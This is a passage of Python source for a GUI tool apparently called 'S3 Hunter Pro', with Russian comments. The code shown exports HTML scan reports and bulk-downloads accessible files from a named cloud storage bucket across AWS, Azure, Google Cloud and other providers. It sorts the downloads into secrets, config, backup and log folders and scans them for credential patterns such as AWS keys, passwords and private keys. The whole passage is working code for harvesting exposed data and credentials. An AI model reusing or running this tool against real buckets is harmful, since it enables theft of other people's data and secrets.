                'filters_applied': {
                    'file_extension_filter': self.filter_by_extension.get(),
                    'keyword_filter': self.filter_by_keywords.get(),
                    'real_aws_check': self.real_aws_check.get()
                }
            },
            'summary': {
                'total_checked': 0,
                'found_accessible': 0,
                'found_forbidden': 0,
                'total_size': 0,
                'files_with_secrets': 0
            },
            'found_items': []  # Здесь должны быть реальные найденные элементы
        }
    
    def _export_to_html(self, filepath, data):
        """Экспорт в HTML с красивым оформлением"""
        html_content = f"""
<!DOCTYPE html>
<html lang="ru">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>S3 Hunter Pro - Отчет анализа SecLists</title>
    <style>
        body {{ font-family: Arial, sans-serif; margin: 20px; background-color: #f5f5f5; }}
        .container {{ max-width: 1200px; margin: 0 auto; background: white; padding: 20px; border-radius: 8px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }}
        .header {{ text-align: center; color: #333; border-bottom: 2px solid #007acc; padding-bottom: 20px; margin-bottom: 30px; }}
        .metadata {{ background: #f8f9fa; padding: 15px; border-radius: 5px; margin-bottom: 20px; }}
        .summary {{ display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 15px; margin-bottom: 30px; }}
        .stat-card {{ background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; padding: 15px; border-radius: 8px; text-align: center; }}
        .stat-number {{ font-size: 2em; font-weight: bold; }}
        .stat-label {{ font-size: 0.9em; opacity: 0.9; }}
        .results-table {{ width: 100%; border-collapse: collapse; margin-top: 20px; }}
        .results-table th, .results-table td {{ padding: 12px; text-align: left; border-bottom: 1px solid #ddd; }}
        .results-table th {{ background-color: #007acc; color: white; }}
        .status-found {{ color: #28a745; font-weight: bold; }}
        .status-forbidden {{ color: #ffc107; font-weight: bold; }}
        .status-error {{ color: #dc3545; }}
        .secrets {{ background: #fff3cd; padding: 2px 6px; border-radius: 3px; font-size: 0.8em; }}
        .footer {{ text-align: center; margin-top: 30px; color: #666; font-size: 0.9em; }}
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>🛡️ S3 Hunter Pro</h1>
            <h2>Отчет анализа SecLists</h2>
        </div>
        
        <div class="metadata">
            <h3>📋 Метаданные анализа</h3>
            <p><strong>Дата и время:</strong> {data['metadata']['timestamp']}</p>
            <p><strong>Категория списка:</strong> {data['metadata']['category']}</p>
            <p><strong>Файл wordlist:</strong> {data['metadata']['wordlist_file']}</p>
            <p><strong>Целевой бакет:</strong> {data['metadata']['bucket_name']}</p>
            <p><strong>Потоков использовано:</strong> {data['metadata']['threads_used']}</p>
            <p><strong>Максимум проверок:</strong> {data['metadata']['max_checks']}</p>
        </div>
        
        <div class="summary">
            <div class="stat-card">
                <div class="stat-number">{data['summary']['total_checked']}</div>
                <div class="stat-label">Всего проверено</div>
            </div>
            <div class="stat-card">
                <div class="stat-number">{data['summary']['found_accessible']}</div>
                <div class="stat-label">Найдено доступных</div>
            </div>
            <div class="stat-card">
                <div class="stat-number">{data['summary']['found_forbidden']}</div>
                <div class="stat-label">Запрещенных (403)</div>
            </div>
            <div class="stat-card">
                <div class="stat-number">{data['summary']['files_with_secrets']}</div>
                <div class="stat-label">С потенциальными секретами</div>
            </div>
        </div>
        
        <h3>🎯 Найденные файлы</h3>
        <table class="results-table">
            <thead>
                <tr>
                    <th>Файл</th>
                    <th>Статус</th>
                    <th>Размер</th>
                    <th>Разрешения</th>
                    <th>Потенциальные секреты</th>
                </tr>
            </thead>
            <tbody>
"""
        
        # Добавляем строки с найденными файлами
        for item in data.get('found_items', []):
            status_class = 'status-found' if item.get('found') else 'status-forbidden' if item.get('status') == 'forbidden' else 'status-error'
            secrets_html = ''.join([f'<span class="secrets">{secret}</span> ' for secret in item.get('secrets', [])])
            
            html_content += f"""
                <tr>
                    <td>{item.get('item', '')}</td>
                    <td class="{status_class}">{item.get('status', '')}</td>
                    <td>{item.get('size', 0):,} bytes</td>
                    <td>{', '.join(item.get('permissions', []))}</td>
                    <td>{secrets_html}</td>
                </tr>
"""
        
        html_content += f"""
            </tbody>
        </table>
        
        <div class="footer">
            <p>Отчет сгенерирован S3 Hunter Pro | {data['metadata']['timestamp']}</p>
        </div>
    </div>
</body>
</html>
"""
        
        with open(filepath, 'w', encoding='utf-8') as f:
            f.write(html_content)
    
    def download_all_found(self):
        """Скачивание всех найденных файлов"""
        if not self.seclists_found_items:
            self.seclists_results.insert("end", "[!] Нет найденных файлов для скачивания\n")
            return
        
        accessible_items = [item for item in self.seclists_found_items if item['found']]
        if not accessible_items:
            self.seclists_results.insert("end", "[!] Нет доступных файлов для скачивания\n")
            return
        
        self.seclists_results.insert("end", f"\n⬇️ НАЧИНАЮ СКАЧИВАНИЕ {len(accessible_items)} ФАЙЛОВ\n")
        threading.Thread(target=self._download_files_thread, args=(accessible_items, "all"), daemon=True).start()
    
    def download_secrets_only(self):
        """Скачивание только файлов с потенциальными секретами"""
        if not self.seclists_found_items:
            self.seclists_results.insert("end", "[!] Нет найденных файлов для скачивания\n")
            return
        
        secret_items = [item for item in self.seclists_found_items if item['found'] and item.get('secrets')]
        if not secret_items:
            self.seclists_results.insert("end", "[!] Нет файлов с секретами для скачивания\n")
            return
        
        self.seclists_results.insert("end", f"\n🔐 НАЧИНАЮ СКАЧИВАНИЕ {len(secret_items)} ФАЙЛОВ С СЕКРЕТАМИ\n")
        threading.Thread(target=self._download_files_thread, args=(secret_items, "secrets"), daemon=True).start()
    
    def download_large_files(self):
        """Скачивание больших файлов (>1MB)"""
        if not self.seclists_found_items:
            self.seclists_results.insert("end", "[!] Нет найденных файлов для скачивания\n")
            return
        
        large_items = [item for item in self.seclists_found_items if item['found'] and item.get('size', 0) > 1024*1024]
        if not large_items:
            self.seclists_results.insert("end", "[!] Нет больших файлов (>1MB) для скачивания\n")
            return
        
        self.seclists_results.insert("end", f"\n📊 НАЧИНАЮ СКАЧИВАНИЕ {len(large_items)} БОЛЬШИХ ФАЙЛОВ\n")
        threading.Thread(target=self._download_files_thread, args=(large_items, "large"), daemon=True).start()
    
    def _download_files_thread(self, items_to_download, download_type):
        """Поток для скачивания файлов"""
        import requests
        import boto3
        from botocore.exceptions import ClientError, NoCredentialsError
        
        try:
            # Создаем папку для скачивания
            timestamp = time.strftime("%Y%m%d_%H%M%S")
            download_dir = os.path.join(os.path.expanduser("~"), "Desktop", f"S3Hunter_Downloads_{self.current_bucket_name}_{timestamp}")
            os.makedirs(download_dir, exist_ok=True)
            self.download_folder = download_dir
            
            # Создаем подпапки по типам
            folders = {
                'configs': os.path.join(download_dir, '01_Configs'),
                'secrets': os.path.join(download_dir, '02_Secrets'),
                'backups': os.path.join(download_dir, '03_Backups'),
                'logs': os.path.join(download_dir, '04_Logs'),
                'other': os.path.join(download_dir, '05_Other')
            }
            
            for folder in folders.values():
                os.makedirs(folder, exist_ok=True)
            
            self.seclists_results.insert("end", f"📁 Папка создана: {download_dir}\n")
            
            # Проверяем AWS доступ
            s3_client = None
            use_aws = self.real_aws_check.get()
            if use_aws:
                try:
                    s3_client = boto3.client('s3')
                    s3_client.list_buckets()
                    self.seclists_results.insert("end", "✅ Используем AWS API для скачивания\n")
                except (NoCredentialsError, ClientError):
                    self.seclists_results.insert("end", "⚠️ AWS недоступен, используем HTTP\n")
                    use_aws = False
            
            downloaded_count = 0
            failed_count = 0
            total_size = 0
            
            provider = self.provider_var.get()
            region = self.region_entry.get().strip() or 'us-east-1'
            
            for i, item in enumerate(items_to_download, 1):
                try:
                    filename = item['item']
                    self.seclists_results.insert("end", f"[{i}/{len(items_to_download)}] Скачиваю: {filename}\n")
                    self.seclists_results.see("end")
                    
                    # Определяем папку назначения
                    target_folder = self._get_target_folder(filename, folders)
                    
                    # Безопасное имя файла
                    safe_filename = self._make_safe_filename(filename)
                    filepath = os.path.join(target_folder, safe_filename)
                    
                    # Скачиваем файл
                    success, file_size = self._download_single_file(
                        self.current_bucket_name, filename, filepath, use_aws, s3_client, provider, region
                    )
                    
                    if success:
                        downloaded_count += 1
                        total_size += file_size
                        self.seclists_results.insert("end", f"   ✅ Скачан ({file_size:,} bytes)\n")
                        
                        # Анализируем содержимое если это текстовый файл
                        if filename.lower().endswith(('.txt', '.json', '.xml', '.yml', '.yaml', '.env', '.config')):
                            secrets_found = self._analyze_file_content(filepath)
                            if secrets_found:
                                self.seclists_results.insert("end", f"   🔐 Найдены секреты: {', '.join(secrets_found)}\n")
                    else:
                        failed_count += 1
                        self.seclists_results.insert("end", f"   ❌ Ошибка скачивания\n")
                    
                    # Небольшая пауза между скачиваниями
                    time.sleep(0.2)
                    
                except Exception as e:
                    failed_count += 1
                    self.seclists_results.insert("end", f"   ❌ Исключение: {str(e)}\n")
            
            # Итоговая статистика
            self.seclists_results.insert("end", f"\n{'='*60}\n")
            self.seclists_results.insert("end", f"📊 ИТОГИ СКАЧИВАНИЯ ({download_type.upper()})\n")
            self.seclists_results.insert("end", f"{'='*60}\n")
            self.seclists_results.insert("end", f"✅ Скачано успешно: {downloaded_count}\n")
            self.seclists_results.insert("end", f"❌ Ошибок: {failed_count}\n")
            self.seclists_results.insert("end", f"📏 Общий размер: {total_size:,} bytes ({total_size/1024/1024:.2f} MB)\n")
            self.seclists_results.insert("end", f"📁 Папка: {download_dir}\n")
            self.seclists_results.insert("end", f"✅ Скачивание завершено!\n")
            self.seclists_results.see("end")
            
        except Exception as e:
            self.seclists_results.insert("end", f"[!] Критическая ошибка скачивания: {str(e)}\n")
    
    def _get_target_folder(self, filename, folders):
        """Определение целевой папки по типу файла"""
        filename_lower = filename.lower()
        
        # Конфигурационные файлы
        if any(word in filename_lower for word in ['config', 'setting', '.env', '.yml', '.yaml', '.json', '.xml']):
            return folders['configs']
        
        # Секреты и ключи
        elif any(word in filename_lower for word in ['secret', 'key', 'token', 'credential', 'password', 'private', 'cert']):
            return folders['secrets']
        
        # Бэкапы
        elif any(word in filename_lower for word in ['backup', 'dump', '.sql', '.bak', '.tar', '.zip', '.7z']):
            return folders['backups']
        
        # Логи
        elif any(word in filename_lower for word in ['log', 'error', 'debug', 'audit', 'access']):
            return folders['logs']
        
        # Остальное
        else:
            return folders['other']
    
    def _make_safe_filename(self, filename):
        """Создание безопасного имени файла"""
        import re
        # Заменяем небезопасные символы
        safe_name = re.sub(r'[<>:"/\\|?*]', '_', filename)
        # Ограничиваем длину
        if len(safe_name) > 200:
            name, ext = os.path.splitext(safe_name)
            safe_name = name[:200-len(ext)] + ext
        return safe_name
    
    def _download_single_file(self, bucket_name, key, filepath, use_aws, s3_client, provider="AWS", region="us-east-1"):
        """Скачивание одного файла"""
        try:
            if use_aws and s3_client:
                # Скачивание через AWS API
                s3_client.download_file(bucket_name, key, filepath)
                file_size = os.path.getsize(filepath)
                return True, file_size
            else:
                # Скачивание через HTTP
                url = f"https://{bucket_name}.s3.amazonaws.com/{key}"
                if provider == "DigitalOcean":
                    url = f"https://{bucket_name}.{region}.digitaloceanspaces.com/{key}"
                elif provider == "Linode":
                    url = f"https://{bucket_name}.{region}.linodeobjects.com/{key}"
                elif provider == "Vultr":
                    url = f"https://{bucket_name}.{region}.vultrobjects.com/{key}"
                elif provider == "Scaleway":
                    url = f"https://{bucket_name}.s3.{region}.scw.cloud/{key}"
                elif provider == "Wasabi":
                    url = f"https://{bucket_name}.s3.wasabisys.com/{key}"
                elif provider == "Google Cloud":
                    url = f"https://storage.googleapis.com/{bucket_name}/{key}"
                elif provider == "Azure":
                    url = f"https://{bucket_name}.blob.core.windows.net/{key}"
                elif provider == "DreamHost":
                    url = f"https://{bucket_name}.objects-us-east-1.dream.io/{key}"
                elif provider == "Alibaba Cloud":
                    url = f"https://{bucket_name}.oss-{region}.aliyuncs.com/{key}"
                elif provider == "Oracle Cloud":
                    url = f"https://{bucket_name}.compat.objectstorage.{region}.oraclecloud.com/{key}"
                else:
                    url = f"https://{bucket_name}.s3.amazonaws.com/{key}"
                
                response = requests.get(url, timeout=30, stream=True)
                
                if response.status_code == 200:
                    with open(filepath, 'wb') as f:
                        for chunk in response.iter_content(chunk_size=8192):
                            f.write(chunk)
                    
                    file_size = os.path.getsize(filepath)
                    return True, file_size
                else:
                    return False, 0
                    
        except Exception as e:
            return False, 0
    
    def _analyze_file_content(self, filepath):
        """Анализ содержимого файла на наличие секретов"""
        try:
            secrets_found = []
            
            with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
                content = f.read(1024 * 10)  # Читаем первые 10KB
            
            content_lower = content.lower()
            
            # Паттерны секретов
            secret_patterns = {
                'AWS Keys': ['aws_access_key', 'aws_secret', 'akia', 'asca'],
                'API Keys': ['api_key', 'apikey', 'api-key'],
                'Passwords': ['password', 'passwd', 'pwd'],
                'Tokens': ['token', 'jwt', 'bearer'],
                'Database': ['db_password', 'database_url', 'connection_string'],
                'Private Keys': ['private_key', '-----begin', 'ssh-rsa'],
                'Hashes': ['md5', 'sha1', 'sha256', 'sha512', 'bcrypt', 'hash', 'password_hash', 'salt']
            }
            
            for category, patterns in secret_patterns.items():
                if any(pattern in content_lower for pattern in patterns):
                    secrets_found.append(category)
            
            return secrets_found
            
        except Exception as e:
            return []
    
    def open_download_folder(self):
        """Открытие папки с загрузками"""
        if not self.download_folder or not os.path.exists(self.download_folder):
            self.seclists_results.insert("end", "[!] Папка загрузок не найдена. Сначала скачайте файлы.\n")
            return
        
        try:
            import subprocess
            import platform
            
            system = platform.system()
            if system == "Windows":
                os.startfile(self.download_folder)
            elif system == "Darwin":
                subprocess.run(["open", self.download_folder])
            else:
                subprocess.run(["xdg-open", self.download_folder])
            
            self.seclists_results.insert("end", f"📁 Открыта папка: {self.download_folder}\n")
            
        except Exception as e:
            self.seclists_results.insert("end", f"[!] Не удалось открыть папку: {str(e)}\n")
    

if __name__ == "__main__":
    app = S3HunterPro()
    app.mainloop()
